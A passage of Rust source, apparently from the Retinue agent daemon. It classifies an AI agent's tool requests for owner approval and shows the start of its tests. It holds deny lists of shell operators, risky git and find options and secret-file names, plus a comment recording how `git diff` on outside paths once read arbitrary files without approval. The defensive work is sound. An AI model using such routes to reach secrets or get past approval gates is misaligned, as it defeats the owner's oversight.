use async_trait::async_trait;
use serde::{Deserialize, Serialize};
use serde_json::Value;
use std::{collections::BTreeMap, path::PathBuf};
use thiserror::Error;
use tokio::sync::mpsc;

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize, Default)]
#[serde(rename_all = "snake_case")]
pub enum ApprovalMode { #[default] Ask, Auto, AcceptEdits, Bypass }
impl ApprovalMode {
    pub fn as_str(self) -> &'static str { match self { Self::Ask => "ask", Self::Auto => "auto", Self::AcceptEdits => "accept_edits", Self::Bypass => "bypass" } }
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct PermissionClassification { pub allowed: bool, pub category: &'static str, pub summary: String }

/// Where one step of a bot's own task list stands. Each provider spells the
/// middle state differently (`in_progress`, `inProgress`); the adapters normalize
/// it here so the daemon and the window only ever see these three.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum PlanItemStatus { Pending, InProgress, Completed }
impl PlanItemStatus {
    pub fn as_str(self) -> &'static str {
        match self { Self::Pending => "pending", Self::InProgress => "in_progress", Self::Completed => "completed" }
    }
}
/// A provider status the task list uses; an unknown one is pending, never completed.
pub fn plan_status(value: &str) -> PlanItemStatus {
    match value.trim().to_ascii_lowercase().replace(['-', ' '], "_").as_str() {
        "completed" | "complete" | "done" => PlanItemStatus::Completed,
        "in_progress" | "inprogress" | "active" | "running" => PlanItemStatus::InProgress,
        _ => PlanItemStatus::Pending,
    }
}

/// One step of the task list a conversation shows under the turn.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct PlanItem { pub text: String, pub status: PlanItemStatus }
impl PlanItem {
    pub fn new(text: &str, status: &str) -> Self {
        Self { text: text.trim().chars().take(PLAN_TEXT_LIMIT).collect(), status: plan_status(status) }
    }
}

/// The most steps a task list keeps: a list longer than this is not a plan the
/// owner can read, and a provider can repeat its own list without bound.
pub const PLAN_ITEMS_LIMIT: usize = 50;
/// The longest step text kept, in characters.
pub const PLAN_TEXT_LIMIT: usize = 300;

/// The provider's to-do tool, under any of the names it ships as (`TodoWrite` in
/// Claude Code, `todowrite` in OpenCode). Its rows are marked `plan` in the tool
/// list so the window can show the task list instead of the tool row.
///
/// Retinue's own `update_todos` reaches a provider under its MCP server's name
/// (`mcp__retinue__update_todos` in Claude Code and Codex, `retinue_update_todos`
/// elsewhere), so the part after the server name is what is matched: its row is
/// the same plan row, not a second row beside the list (3 December 2026).
pub fn is_plan_tool(name: &str) -> bool {
    let name: String = name.chars().filter(|c| c.is_ascii_alphanumeric()).map(|c| c.to_ascii_lowercase()).collect();
    let bare = name.rsplit_once("retinue").map_or(name.as_str(), |(_, tail)| tail);
    matches!(bare, "todowrite" | "todo" | "todos" | "updatetodos" | "writetodos" | "updatetodo")
}

/// The steps in a provider's `{content, status}` array: Claude Code's `TodoWrite`
/// `todos`, OpenCode's `todowrite` input and the ACP `plan` update's `entries`
/// all use that shape. Anything else in the array is skipped rather than guessed
/// at; `text` is accepted where a provider spells the field that way, and `title`
/// for Antigravity's own `update_steps` checklist (`{title, status: "done"}`,
/// issue #15).
pub fn plan_items_from_todos(todos: Option<&Value>) -> Vec<PlanItem> {
    let Some(items) = todos.and_then(Value::as_array) else { return Vec::new() };
    items.iter()
        .filter_map(|item| {
            let text = item["content"].as_str().or_else(|| item["text"].as_str()).or_else(|| item["title"].as_str()).map(str::trim).filter(|text| !text.is_empty())?;
            Some(PlanItem::new(text, item["status"].as_str().unwrap_or("")))
        })
        .take(PLAN_ITEMS_LIMIT)
        .collect()
}

/// The linked computer's screen tools (`AGENTS.md`, 14 November 2026). A pixel
/// click cannot be classified the way a file edit can, so these belong to their
/// own category and always ask; the name may arrive prefixed with the MCP
/// server (`mcp__vps-computer__computer_click`), so it is matched anywhere.
pub const COMPUTER_INPUT_TOOLS: [&str; 6] = ["computer_screenshot", "computer_click", "computer_move", "computer_type", "computer_key", "computer_scroll"];

/// The screen tool this request names, if it names one.
pub fn computer_input_tool(kind: &str) -> Option<&'static str> {
    let kind = kind.to_ascii_lowercase();
    COMPUTER_INPUT_TOOLS.iter().copied().find(|tool| kind.contains(tool))
}

/// Presentation only: never used to classify permissions. Raw tool input stays
/// separate so a collapsed activity row can name the work without dumping it.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct ToolActivity {
    pub category: &'static str,
    pub verb: &'static str,
    pub target: Option<String>,
    pub label: String,
}

pub fn tool_activity(kind: &str, raw: &Value, fallback: &str) -> ToolActivity {
    let input = [&raw["input"], &raw["arguments"], &raw["rawInput"]]
        .into_iter().find(|value| value.is_object()).unwrap_or(raw);
    let field = |keys: &[&str]| keys.iter().find_map(|key| {
        raw[*key].as_str().or_else(|| input[*key].as_str())
            .map(str::trim).filter(|value| !value.is_empty())
    });
    let name = raw["name"].as_str().or(raw["tool"].as_str()).unwrap_or(kind);
    let name = name.to_ascii_lowercase();
    let kind = kind.to_ascii_lowercase();
    let is = |names: &[&str]| names.contains(&name.as_str()) || names.contains(&kind.as_str());
    let command = field(&["command"]).map(str::to_owned)
        .or_else(|| raw["command"].as_array().map(|parts| parts.iter().filter_map(Value::as_str).collect::<Vec<_>>().join(" ")))
        .or_else(|| is(&["execute", "exec", "bash", "shell", "terminal", "command", "commandexecution"])
            .then(|| raw["rawInput"].as_str().map(str::to_owned)).flatten());
    let path = field(&["path", "file_path", "filePath"])
        .or_else(|| raw["locations"][0]["path"].as_str())
        .or_else(|| raw["changes"][0]["path"].as_str());
    let changes = raw["changes"].as_array().map(|items| items.len()).unwrap_or(0);
    let pattern = field(&["pattern", "query"]).or_else(|| raw["action"]["query"].as_str());
    let url = field(&["url"]);
    // The tool or kind decides the category first. A bare `command` argument
    // only counts when the row has no identity of its own, so an MCP tool that
    // happens to take a `command` argument is not called a shell command.
    let dynamic = |value: &str| matches!(value, "" | "other" | "tool" | "tool call");
    let has_identity = !(dynamic(name.as_str()) && dynamic(kind.as_str()));
    let command_tool = is(&["execute", "exec", "bash", "shell", "terminal", "command", "commandexecution"]);
    let (category, verb, target, empty) = if command_tool {
        ("command", "Ran", command.clone(), "a command")
    } else if is(&["read", "imageview", "notebook_read", "notebookread"]) {
        ("read", "Read", path.map(str::to_owned), "a file")
    } else if is(&["edit", "write", "file_edit", "file_write", "filechange", "notebookedit"]) {
        let target = if changes > 1 { Some(format!("{changes} files")) } else { path.map(str::to_owned) };
        ("file", "Edited", target, "files")
    } else if is(&["list", "ls"]) {
        ("read", "Listed", path.map(str::to_owned), "files")
    } else if is(&["fetch", "webfetch"]) {
        // A host is enough in the row; the full URL stays in tool detail.
        let host = url.and_then(|url| url.split_once("://").map(|(_, rest)| rest))
            .and_then(|rest| rest.split(['/', '?', '#']).next())
            .map(|host| host.rsplit('@').next().unwrap_or(host).to_owned());
        ("search", "Fetched", host, "a page")
    } else if is(&["glob", "grep", "search", "websearch", "web_search"]) {
        let target = pattern.map(|pattern| match path {
            Some(path) => format!("{pattern} in {path}"),
            None => pattern.to_owned(),
        }).or_else(|| path.map(str::to_owned));
        ("search", "Searched", target, "files or the web")
    } else if command.is_some() && !has_identity {
        ("command", "Ran", command, "a command")
    } else {
        ("tool", "Used", None, "a tool")
    };
    let head = |value: &str| -> String {
        let line = value.lines().next().unwrap_or("").split_whitespace().collect::<Vec<_>>().join(" ");
        let chars: Vec<char> = line.chars().collect();
        if chars.len() > 80 { format!("{}…", chars[..80].iter().collect::<String>()) } else { line }
    };
    // A path keeps its file name, so it is shortened from the left.
    let tail = |value: &str| -> String {
        let line = value.lines().next().unwrap_or("").split_whitespace().collect::<Vec<_>>().join(" ");
        let chars: Vec<char> = line.chars().collect();
        if chars.len() > 80 { format!("…{}", chars[chars.len() - 80..].iter().collect::<String>()) } else { line }
    };
    let meaningful_fallback = !fallback.trim().is_empty()
        && ![name.as_str(), kind.as_str(), "tool call"].contains(&fallback.to_ascii_lowercase().as_str());
    let label = if category == "tool" {
        head(if fallback.trim().is_empty() { "Used a tool" } else { fallback })
    } else if target.is_none() && meaningful_fallback {
        if category == "command" {
            format!("Ran {}", head(fallback).trim_start_matches("Ran "))
        } else {
            head(fallback)
        }
    } else if category == "command" {
        format!("Ran {}", target.as_deref().map(head).filter(|text| !text.is_empty()).unwrap_or_else(|| empty.into()))
    } else if category == "search" {
        let target = match (pattern, path) {
            (Some(pattern), Some(path)) => format!("{} in {}", head(pattern), tail(path)),
            (Some(pattern), None) => head(pattern),
            (None, Some(path)) => tail(path),
            (None, None) => target.as_deref().map(head).unwrap_or_default(),
        };
        format!("{verb} {}", if target.is_empty() { empty.into() } else { target })
    } else {
        format!("{verb} {}", target.as_deref().map(tail).filter(|text| !text.is_empty()).unwrap_or_else(|| empty.into()))
    };
    ToolActivity { category, verb, target, label }
}

/// A one-line explanation of a permission request for the approval card and the
/// denial notice: the classifier's category, then the exact path or command it
/// judged. FIX39 item 19.5: a denial now always says *what* it was (the
/// category) and *where* (the path), so "denied" is no longer anonymous.
/// Presentation only; it never decides anything.
pub fn permission_summary(tool_kind:&str,raw:&Value,project:&std::path::Path)->String{
    let kind=tool_kind.to_ascii_lowercase();
    // A screen tool has no path to name, so its own classifier line is the card.
    if computer_input_tool(&kind).is_some() { return classify_permission(tool_kind, raw, project).summary; }
    let target = if ["shell","bash","command","terminal"].contains(&kind.as_str()) {
        let s=raw.get("command").and_then(Value::as_str).or_else(||raw.get("rawInput").and_then(Value::as_str)).or_else(||raw["toolCall"]["rawInput"].as_str()).or_else(||raw["params"]["toolCall"]["rawInput"].as_str()).or_else(||raw.as_str()).unwrap_or("");
        command_head(s)
    } else {
        fn path(v:&Value)->Option<&str>{match v{Value::Object(m)=>m.iter().find_map(|(k,v)|if ["path","file_path","filePath","target","uri"].contains(&k.as_str()){v.as_str()}else{path(v)}),Value::Array(a)=>a.iter().find_map(path),_=>None}}
        path(raw).unwrap_or("unknown").to_owned()
    };
    let classified = classify_permission(tool_kind, raw, project);
    // A browser card has no path to name: the classifier's own sentence already
    // says what the tool would do ("Click on a page in the bot computer's browser"),
    // and what would be typed must never appear on it.
    if classified.category == "BROWSER" {
        return classified.summary;
    }
    let target = target.chars().take(120).collect::<String>();
    format!("{}: {}", classified.category, target)
}

/// Conservative, daemon-callable classifier. Any missing or ambiguous evidence fails closed.
pub fn classify_permission(
    tool_kind: &str,
    raw: &Value,
    project: &std::path::Path,
) -> PermissionClassification {
    let kind = tool_kind.to_ascii_lowercase();
    // The browser on the linked computer (14 November 2026) is its own category:
    // the card says what it is, `accept_edits` never covers it (that arm only
    // matches EDIT and READ) and `auto` never approves it, so every page action
    // asks. Browsing has nothing to do with the project, so this returns before
    // the project is resolved. The tool is still decided by the daemon's own
    // gates; this only names the card and keeps it asking.
    if let Some(browser) = browser_permission(&kind) {
        return browser;
    }
    // The computer's screen tools first: they act on a desktop, not on a file,
    // so no path and no mode can make one safe. Always ask, never rememberable
    // (`allowed: false` is what removes "Always allow" from the card).
    if let Some(tool) = computer_input_tool(&kind) {
        return PermissionClassification {
            allowed: false,
            category: "COMPUTER_INPUT",
            summary: format!("COMPUTER_INPUT: {}", computer_input_summary(tool, raw).chars().take(140).collect::<String>()),
        };
    }
    let read = ["read", "glob", "grep", "list", "search", "notebook_read"];
    let edit = ["edit", "write", "file_edit", "file_write"];
    let mut paths = Vec::new();

    fn collect(value: &Value, out: &mut Vec<String>) {
        match value {
            Value::Object(map) => {
                for (key, child) in map {
                    if ["path", "file_path", "filePath", "target", "uri"].contains(&key.as_str()) {
                        if let Some(path) = child.as_str() {
                            out.push(path.to_owned());
                        }
                    } else {
                        collect(child, out);
                    }
                }
            }
            Value::Array(values) => {
                for child in values {
                    collect(child, out);
                }
            }
            _ => {}
        }
    }

    collect(raw, &mut paths);
    let project = match project.canonicalize() {
        Ok(path) => path,
        Err(_) => return denied(&kind, "unknown"),
    };
    let worktree = project
        .ancestors()
        .find(|path| path.join(".git").exists())
        .map(std::path::Path::to_path_buf);

    if read.contains(&kind.as_str()) || edit.contains(&kind.as_str()) {
        if paths.is_empty() {
            return denied(&kind, "unknown");
        }
        for input in &paths {
            if !safe_command_path(input, &project, worktree.as_deref(), read.contains(&kind.as_str())) {
                return denied(&kind, input);
            }
        }
        return PermissionClassification {
            allowed: true,
            category: if read.contains(&kind.as_str()) { "READ" } else { "EDIT" },
            summary: safe_summary(&kind, paths.first().map(String::as_str).unwrap_or("")),
        };
    }

    if ["shell", "bash", "command", "terminal"].contains(&kind.as_str()) {
        let command = raw
            .get("command")
            .and_then(Value::as_str)
            .or_else(|| raw.get("rawInput").and_then(Value::as_str))
            .or_else(|| raw["toolCall"]["rawInput"].as_str())
            .or_else(|| raw["params"]["toolCall"]["rawInput"].as_str())
            .or_else(|| raw.as_str())
            .unwrap_or("");
        let summary = command_head(command);
        if command.is_empty() || has_shell_operator(command) {
            return denied(&kind, &summary);
        }
        let Some(words) = tokenize_command(command) else {
            return denied(&kind, &summary);
        };
        if words.is_empty() {
            return denied(&kind, "unknown");
        }
        let head = normalize_executable(&words[0]);
        let safe = match head.as_str() {
            "git" => safe_git(&words),
            "ls" | "dir" => words.iter().skip(1).all(|word| {
                !word.starts_with('-') && safe_command_path(word, &project, worktree.as_deref(), true)
            }),
            "pwd" | "echo" => true,
            "rg" | "grep" => safe_search(&words, &project, worktree.as_deref()),
            // By a pattern, the shell may hand over a secret file nobody named (owner, 26 December 2026).
            "cat" | "type" => {
                !command.contains(['*', '?', '[', '{'])
                    && !unsafe_command_arguments(&words)
                    && !words.iter().skip(1).any(|word| word.starts_with('-'))
                    && words.iter().skip(1).all(|word| {
                        safe_command_path(word, &project, worktree.as_deref(), true)
                    })
            }
            "find" => safe_find(&words, &project, worktree.as_deref()),
            "node" => words.get(1).is_some_and(|arg| arg == "--version" || arg == "-v"),
            _ => false,
        };
        if safe {
            return PermissionClassification {
                allowed: true,
                category: "SAFE_COMMANDS",
                summary: safe_summary(&kind, &summary),
            };
        }
        return denied(&kind, &summary);
    }
    denied(&kind, "unknown")
}

/// The browser on the linked computer, as the permission category `BROWSER`.
/// Always asked: `allowed` is false, so no mode, no remembered rule and no
/// `accept_edits` covers it, and the card's summary says what the tool would do.
/// One source of truth for the category: `browser.rs` offers the tools and the
/// daemon gates them, but the name the owner's card carries is decided here.
fn browser_permission(kind: &str) -> Option<PermissionClassification> {
    // Providers prefix an MCP tool with a server name: `mcp__vps-browser__browser_click`.
    let bare = kind.rsplit("__").next().unwrap_or(kind);
    let verb = match bare {
        "browser_open" => "Open a page",
        "browser_snapshot" => "Read a page",
        "browser_click" => "Click on a page",
        "browser_type" => "Type on a page",
        "browser_press" => "Press a key on a page",
        "browser_back" => "Go back a page",
        "browser_screenshot" => "Take a picture of a page",
        _ => return None,
    };
    Some(PermissionClassification { allowed: false, category: "BROWSER", summary: format!("BROWSER: {verb} in the bot computer's browser") })
}

fn has_shell_operator(command: &str) -> bool {
    ["&&", "||", ";", "|", ">", "<", "`", "$", "%", "!", "&", "\n", "\r", "\t", "\u{000b}", "\u{000c}"]
        .iter()
        .any(|operator| command.contains(operator))
}

fn tokenize_command(command: &str) -> Option<Vec<String>> {
    let mut words = Vec::new();
    let mut current = String::new();
    let mut quote = None;
    let mut escaped = false;
    for ch in command.chars() {
        if escaped {
            current.push(ch);
            escaped = false;
            continue;
        }
        if ch == '\\' && quote != Some('\'') {
            escaped = true;
            continue;
        }
        if let Some(active) = quote {
            if ch == active {
                quote = None;
            } else {
                current.push(ch);
            }
        } else if ch == '"' || ch == '\'' {
            quote = Some(ch);
        } else if ch.is_whitespace() {
            if !current.is_empty() {
                words.push(std::mem::take(&mut current));
            }
        } else {
            current.push(ch);
        }
    }
    if escaped || quote.is_some() {
        return None;
    }
    if !current.is_empty() {
        words.push(current);
    }
    Some(words)
}

fn normalize_executable(word: &str) -> String {
    let base = word.rsplit(['/', '\\']).next().unwrap_or(word);
    let lower = base.to_ascii_lowercase();
    lower.strip_suffix(".exe").unwrap_or(&lower).to_owned()
}

/// Whether a git operand can name a file outside the project. Given two paths of
/// which one is outside the repository, `git diff` compares them as plain files and
/// prints them, so `git diff /etc/hostname /dev/null` read any file in the account
/// with no card (24 December 2026). Ranges (`HEAD..main`) and remote branches
/// (`origin/main`) name commits and are not paths.
fn git_operand_leaves_project(word: &str) -> bool {
    word.starts_with(['/', '\\', '~'])
        // The shell writes `{/etc/hostname,/dev/null}` out as two operands.
        || (word.contains('{') && word.contains(','))
        || word.split(['/', '\\']).any(|segment| segment == "..")
}

fn safe_git(words: &[String]) -> bool {
    if unsafe_command_arguments(words) {
        return false;
    }
    let Some(subcommand) = words.get(1).map(|word| word.to_ascii_lowercase()) else {
        return false;
    };
    if words.iter().skip(2).any(|word| {
        word == "-c"
            || word.starts_with("-c=")
            || ["--output", "--ext-diff", "--textconv", "--git-dir", "--work-tree", "-C", "--no-index"]
                .contains(&word.as_str())
            || word.starts_with("--output=")
            || word.starts_with("--git-dir=")
            || word.starts_with("--work-tree=")
            || git_operand_leaves_project(word)
    }) {
        return false;
    }
    if subcommand == "branch" {
        return words.iter().skip(2).all(|word| {
            ["-a", "-r", "-v", "-vv", "--list", "--show-current"].contains(&word.as_str())
        });
    }
    ["status", "diff", "log", "show", "rev-parse"].contains(&subcommand.as_str())
        && words.iter().skip(2).all(|word| !word.starts_with('-') || safe_relative_arg(word))
}

fn safe_search(words: &[String], project: &std::path::Path, worktree: Option<&std::path::Path>) -> bool {
    if unsafe_command_arguments(words) {
        return false;
    }
    let command = normalize_executable(&words[0]);
    let mut index = 1;
    let mut operands = Vec::new();
    let mut options_ended = false;
    let mut saw_pattern = false;

    while index < words.len() {
        let word = words[index].as_str();
        if options_ended {
            operands.push(word);
            index += 1;
            continue;
        }
        if word == "--" {
            options_ended = true;
            index += 1;
            continue;
        }
        if !word.starts_with('-') || word == "-" {
            if !saw_pattern {
                saw_pattern = true;
            } else {
                operands.push(word);
            }
            index += 1;
            continue;
        }

        let option = word.to_ascii_lowercase();
        if ["--pre", "--pre-glob", "--hostname-bin", "--search-zip", "-z"]
            .contains(&option.as_str())
            || option.starts_with("--pre=")
            || option.starts_with("--pre-glob=")
            || option.starts_with("--hostname-bin=")
            || option.starts_with("--search-zip=")
        {
            return false;
        }

        if command == "rg" {
            if [
                "-i", "-n", "-h", "-v", "-w", "-x", "-f", "-s", "-F", "-S", "-H",
                "--heading", "--no-heading", "--line-number", "--no-line-number", "--column",
                "--no-column", "--hidden", "--no-ignore", "--no-messages", "--count",
                "--count-matches", "--files", "--files-with-matches", "--files-without-match",
            ]
                .contains(&option.as_str())
            {
                if option == "-f" { return false; }
                index += 1;
                continue;
            }
            if [
                "-e", "--regexp", "-g", "--glob", "-t", "--type", "-T", "--type-not", "-A",
                "--after-context", "-B", "--before-context", "-C", "--context", "-m",
                "--max-count", "--maxdepth", "--sort",
            ]
                .contains(&option.as_str())
            {
                index += 1;
                if index >= words.len() || words[index].starts_with('-') { return false; }
                if matches!(option.as_str(), "-g" | "--glob")
                    && !safe_glob_arg(&words[index])
                {
                    return false;
                }
                index += 1;
                continue;
            }
            if ["-e", "-g", "-t", "-T", "-A", "-B", "-C", "-m"]
                .iter()
                .any(|prefix| option.starts_with(prefix) && option.len() > prefix.len())
            {
                if option.starts_with("-g") && !safe_glob_arg(&word[2..]) { return false; }
                index += 1;
                continue;
            }
            if [
                "--regexp=", "--glob=", "--type=", "--type-not=", "--after-context=",
                "--before-context=", "--context=", "--max-count=", "--maxdepth=", "--sort=",
            ]
                .iter().any(|prefix| option.starts_with(prefix))
            {
                if let Some(glob) = option.strip_prefix("--glob=") {
                    if !safe_glob_arg(glob) { return false; }
                }
                index += 1;
                continue;
            }
            return false;
        }

        if [
            "-i", "-n", "-v", "-w", "-x", "-c", "-l", "-L", "-q", "-H", "-h", "-s", "-r",
            "-R", "-E", "-F", "--ignore-case", "--line-number", "--count", "--with-filename",
            "--no-filename", "--recursive", "--extended-regexp", "--fixed-strings",
            "--word-regexp", "--line-regexp", "--no-messages", "--color", "--colour",
        ]
            .contains(&option.as_str())
        {
            index += 1;
            continue;
        }
        if ["-e", "--regexp", "--include", "--exclude", "--include-dir", "--exclude-dir"]
            .contains(&option.as_str())
            {
                index += 1;
                if index >= words.len() || words[index].starts_with('-') { return false; }
                if matches!(option.as_str(), "--include" | "--exclude" | "--include-dir" | "--exclude-dir")
                    && !safe_glob_arg(&words[index])
                {
                    return false;
                }
                index += 1;
            continue;
        }
        if option == "-f" || option.starts_with("-f") {
            let path = if option == "-f" {
                index += 1;
                if index >= words.len() { return false; }
                words[index].as_str()
            } else {
                &word[2..]
            };
            if !safe_command_path(path, project, worktree, true) { return false; }
            index += 1;
            continue;
        }
        if ["--regexp=", "--include=", "--exclude=", "--include-dir=", "--exclude-dir="]
            .iter().any(|prefix| option.starts_with(prefix))
        {
            if ["--include=", "--exclude=", "--include-dir=", "--exclude-dir="]
                .iter()
                .any(|prefix| option.strip_prefix(prefix).is_some_and(|value| !safe_glob_arg(value)))
            {
                return false;
            }
            index += 1;
            continue;
        }
        return false;
    }

    saw_pattern && operands.iter().all(|path| safe_command_path(path, project, worktree, true))
}

fn safe_glob_arg(value: &str) -> bool {
    !value.starts_with('/')
        && !value.starts_with('\\')
        && !foreign_windows_absolute(value)
        && !value.replace('\\', "/").split('/').any(|part| part == "..")
        && !unsafe_secret_spelling(value)
}

fn safe_find(words: &[String], project: &std::path::Path, worktree: Option<&std::path::Path>) -> bool {
    if unsafe_command_arguments(words) {
        return false;
    }
    let denied_options = [
        "-ok", "-okdir", "-execdir", "-fprint", "-fprint0", "-fprintf", "-fls", "-delete",
        "-exec",
    ];
    if words.iter().skip(1).any(|word| {
        denied_options.iter().any(|bad| word.eq_ignore_ascii_case(bad))
    }) {
        return false;
    }
    let Some(root) = words.get(1) else { return false; };
    if root.starts_with('-') || !safe_command_path(root, project, worktree, true) {
        return false;
    }
    let value_options = [
        "-name", "-iname", "-path", "-ipath", "-type", "-size", "-mtime", "-mmin", "-atime",
        "-amin", "-ctime", "-cmin", "-perm", "-user", "-group", "-uid", "-gid", "-inum",
        "-links", "-maxdepth", "-mindepth", "-newer",
    ];
    let flags = [
        "-print", "-print0", "-ls", "-depth", "-empty", "-readable", "-writable", "-executable",
        "-hidden", "-true", "-false", "-prune", "-and", "-a", "-or", "-o", "!", "(", ")",
    ];
    let mut index = 2;
    while index < words.len() {
        let token = words[index].to_ascii_lowercase();
        if flags.contains(&token.as_str()) {
            index += 1;
            continue;
        }
        if value_options.contains(&token.as_str()) {
            index += 1;
            if index >= words.len() { return false; }
            let value = &words[index];
            if matches!(token.as_str(), "-path" | "-ipath") && unsafe_secret_spelling(value) {
                return false;
            }
            if token == "-newer" && !safe_command_path(value, project, worktree, true) {
                return false;
            }
            index += 1;
            continue;
        }
        return false;
    }
    true
}

fn unsafe_secret_spelling(value: &str) -> bool {
    let normalized = value.replace('\\', "/").to_ascii_lowercase();
    normalized.split('/').any(|segment| {
        segment.contains(".git")
            || segment.contains(".env")
            || segment.ends_with(".pem")
            || segment.ends_with(".key")
            || ["credential", "credentials", "token", "secret"]
                .iter()
                .any(|needle| segment.contains(needle))
    })
}

fn safe_command_path(
    input: &str,
    project: &std::path::Path,
    worktree: Option<&std::path::Path>,
    allow_worktree: bool,
) -> bool {
    if unsafe_path_spelling(input) {
        return false;
    }
    let Some(normalized) = normalize_path_spelling(input) else { return false; };
    if foreign_windows_absolute(&normalized) { return false; }
    let path = std::path::Path::new(&normalized);
    let candidate = if path.is_absolute() { path.to_path_buf() } else { project.join(path) };
    let Some(resolved) = canonicalize_target(&candidate) else { return false; };
    let in_project = path_within(&resolved, project);
    let in_worktree = allow_worktree && worktree.is_some_and(|root| path_within(&resolved, root));
    if !in_project && !in_worktree { return false; }
    let relative = resolved.strip_prefix(project).unwrap_or(&resolved).to_string_lossy().replace('\\', "/");
    let lower = relative.to_ascii_lowercase();
    if lower.split('/').any(|segment| segment == ".git") { return false; }
    let base = lower.rsplit('/').next().unwrap_or(&lower);
    !(base.starts_with(".env")
        || [".pem", ".key"].iter().any(|suffix| base.ends_with(suffix))
        || ["credential", "credentials", "token", "secret"].iter().any(|needle| base.contains(needle)))
}
fn unsafe_command_arguments(words: &[String]) -> bool {
    words.iter().skip(1).any(|word| {
        word == "--"
            || word.starts_with('@')
            || unsafe_path_spelling(word)
            || word.chars().any(|ch| matches!(ch, '\u{2215}' | '\u{2044}' | '\u{FF0F}' | '\u{29F8}'))
    })
}
fn unsafe_path_spelling(value: &str) -> bool {
    if value == "." || value == ".." {
        return false;
    }
    if value.contains(':') || value.ends_with(['.', ' ']) {
        return true;
    }
    let base = value.rsplit(['/', '\\']).next().unwrap_or(value);
    let stem = base.split('.').next().unwrap_or(base).trim_end_matches(['.', ' ']);
    let upper = stem.to_ascii_uppercase();
    matches!(upper.as_str(), "CON" | "PRN" | "AUX" | "NUL" | "COM1" | "COM2" | "COM3" | "COM4" | "COM5" | "COM6" | "COM7" | "COM8" | "COM9" | "LPT1" | "LPT2" | "LPT3" | "LPT4" | "LPT5" | "LPT6" | "LPT7" | "LPT8" | "LPT9")
        || base.contains('~')
}
fn foreign_windows_absolute(input:&str)->bool{
    #[cfg(not(windows))] {let b=input.as_bytes();(b.len()>=3&&b[0].is_ascii_alphabetic()&&b[1]==b':'&&(b[2]==b'\\'||b[2]==b'/'))||input.starts_with("\\\\")||input.contains('\\')}
    #[cfg(windows)] {let _=input;false}
}
fn normalize_path_spelling(input:&str)->Option<String>{
    if input.is_empty()||input.contains('\0'){return None}
    let slash=input.replace('\\',"/");let bytes=slash.as_bytes();
    let (prefix,rest,absolute)=if slash.starts_with("//"){("//".to_owned(),slash.trim_start_matches('/'),true)}else if bytes.len()>=3&&bytes[0].is_ascii_alphabetic()&&bytes[1]==b':'&&bytes[2]==b'/'{(format!("{}:/",bytes[0] as char),&slash[3..],true)}else if slash.starts_with('/') {("/".to_owned(),slash.trim_start_matches('/'),true)}else{(String::new(),slash.as_str(),false)};
    let mut parts=Vec::new();for part in rest.split('/') {match part {""|"."=>{},".."=>{if parts.last().is_some_and(|p|*p!=".."){parts.pop();}else if absolute{return None}else{parts.push("..")}},_=>parts.push(part)}}
    let joined=parts.join("/");Some(if prefix=="//"{format!("//{joined}")}else if prefix.ends_with("/"){format!("{prefix}{joined}")}else if prefix.is_empty(){joined}else{format!("{prefix}{joined}")})
}
fn canonicalize_target(path:&std::path::Path)->Option<std::path::PathBuf>{
    if let Ok(p)=path.canonicalize(){return Some(p)}
    let name=path.file_name()?;let parent=path.parent()?;
    let canonical_parent=parent.canonicalize().ok()?;Some(canonical_parent.join(name))
}
fn safe_relative_arg(word:&str)->bool{let w=word.trim_matches('"');let p=std::path::Path::new(w);!p.is_absolute()&&!foreign_windows_absolute(w)&&!w.contains("..\\")&&!w.starts_with("../")}
fn path_within(path:&std::path::Path,root:&std::path::Path)->bool{
    #[cfg(windows)] {let p=path.to_string_lossy().replace('\\',"/").to_ascii_lowercase();let r=root.to_string_lossy().replace('\\',"/").trim_end_matches('/').to_ascii_lowercase();p==r||p.strip_prefix(&r).is_some_and(|tail|tail.starts_with('/'))}
    #[cfg(not(windows))] {path.starts_with(root)}
}
fn command_head(s:&str)->String { let mut words=s.split_whitespace();let Some(first)=words.next()else{return "unknown".into()};let head=match first.to_ascii_lowercase().as_str(){"git"=>words.next().map(|sub|format!("git {sub}")),"node"=>words.next().filter(|arg|*arg=="--version"||*arg=="-v").map(|arg|format!("node {arg}")),_=>None}.unwrap_or_else(||first.to_owned());head.chars().take(120).collect() }
fn safe_summary(kind:&str,value:&str)->String { format!("{}: {}",kind.chars().take(24).collect::<String>(),value.chars().take(120).collect::<String>()) }
fn denied(kind:&str,value:&str)->PermissionClassification { PermissionClassification{allowed:false,category:"ASKED",summary:safe_summary(kind,value)} }

/// What a screen tool is about to do, for its approval card: the action, a
/// point or a key name, and for typing only the number of characters. The typed
/// text itself is never shown, here or anywhere else.
fn computer_input_summary(tool: &str, raw: &Value) -> String {
    let arg = |key: &str| [&raw[key], &raw["input"][key], &raw["arguments"][key]].into_iter().find(|value| !value.is_null()).cloned();
    match tool {
        "computer_screenshot" => "take a screenshot".to_owned(),
        "computer_type" => {
            let count = arg("text").and_then(|value| value.as_str().map(|text| text.chars().count())).unwrap_or(0);
            format!("type {count} characters")
        }
        "computer_key" => arg("keys").and_then(|value| value.as_str().map(str::to_owned)).map(|keys| format!("press {keys}")).unwrap_or_else(|| "press a key".to_owned()),
        other => {
            let action = match other { "computer_click" => "click", "computer_move" => "move the pointer", _ => "scroll" };
            let x = arg("x").and_then(|value| value.as_i64());
            let y = arg("y").and_then(|value| value.as_i64());
            match (x, y) { (Some(x), Some(y)) => format!("{action} at {x}, {y}"), _ => action.to_owned() }
        }
    }
}

#[cfg(test)]
mod approval_tests {
    use super::*;
    use serde_json::json;
    use std::{fs, path::PathBuf, sync::atomic::{AtomicU64, Ordering}, time::{SystemTime, UNIX_EPOCH}};
    fn project() -> PathBuf {
        static NEXT_TEMP_ID: AtomicU64 = AtomicU64::new(1);
        let p = std::env::temp_dir().join(format!(
            "retinue-policy-{}-{}-{}",
            std::process::id(),
            SystemTime::now().duration_since(UNIX_EPOCH).unwrap().as_nanos(),
            NEXT_TEMP_ID.fetch_add(1, Ordering::Relaxed),
        ));
        fs::create_dir_all(p.join(".git")).unwrap();
        fs::write(p.join("readme.md"), "x").unwrap();
        fs::write(p.join("edit.txt"), "x").unwrap();
        fs::write(p.join(".env.local"), "x").unwrap();
        p.canonicalize().unwrap()
    }
    #[test]
    fn classifier_table_fails_closed_and_accepts_only_safe_categories() {
        let p = project();
        fs::write(p.join("secret.pem"), "key").unwrap();
